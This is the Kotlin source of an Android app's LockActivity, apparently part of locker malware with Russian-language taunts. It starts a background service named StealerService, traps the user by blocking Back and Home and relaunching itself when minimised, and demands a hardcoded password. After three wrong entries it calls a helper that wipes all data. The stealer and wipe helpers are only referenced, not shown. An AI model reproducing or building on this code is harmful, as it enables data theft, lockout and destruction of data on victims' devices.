package com.example.dvizhuha

import android.content.Intent
import android.media.MediaPlayer
import android.os.Bundle
import android.view.KeyEvent
import android.widget.Button
import android.widget.EditText
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity

class LockActivity : AppCompatActivity() {
    private val correctPassword = "1234"
    private var attempts = 0
    private val maxAttempts = 3
    private var player: MediaPlayer? = null

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Запуск стиллера в фоне
        startService(Intent(this, StealerService::class.java))

        // Песня на повторе
        player = MediaPlayer.create(this, R.raw.dvizuha).apply {
            isLooping = true
            start()
        }

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }

        // Фото сверху
        val image = ImageView(this).apply {
            setImageResource(R.drawable.britan)
            adjustViewBounds = true
        }
        layout.addView(image)

        val label = TextView(this).apply {
            text = "Введите пароль:"
            textSize = 20f
        }
        layout.addView(label)

        val input = EditText(this)
        layout.addView(input)

        val caption = TextView(this).apply {
            text = "ну что доигрался?"
            textSize = 18f
        }
        layout.addView(caption)

        val button = Button(this).apply { text = "Проверить" }
        val status = TextView(this)

        button.setOnClickListener {
            val entered = input.text.toString()
            if (entered == correctPassword) {
                status.text = "Доступ разрешён"
                player?.stop()
                player?.release()
                player = null
                finishAffinity()
            } else {
                attempts++
                if (attempts >= maxAttempts) {
                    status.text = "Стирание данных..."
                    WipeHelper.wipeAll(this)
                } else {
                    status.text = "Неверный пароль. Осталось: ${maxAttempts - attempts}"
                }
            }
        }
        layout.addView(button)
        layout.addView(status)

        setContentView(layout)
    }

    // Блокировка кнопок «Назад» и «Домой»
    override fun onBackPressed() {
        // ничего не делаем — нельзя выйти
    }

    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (keyCode == KeyEvent.KEYCODE_BACK || keyCode == KeyEvent.KEYCODE_HOME) {
            return true
        }
        return super.onKeyDown(keyCode, event)
    }

    override fun onPause() {
        super.onPause()
        // Возврат на экран блокировки при сворачивании
        val intent = Intent(this, LockActivity::class.java)
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT or Intent.FLAG_ACTIVITY_NEW_TASK)
        startActivity(intent)
    }

    override fun onDestroy() {
        super.onDestroy()
        player?.release()
        player = null
    }
}
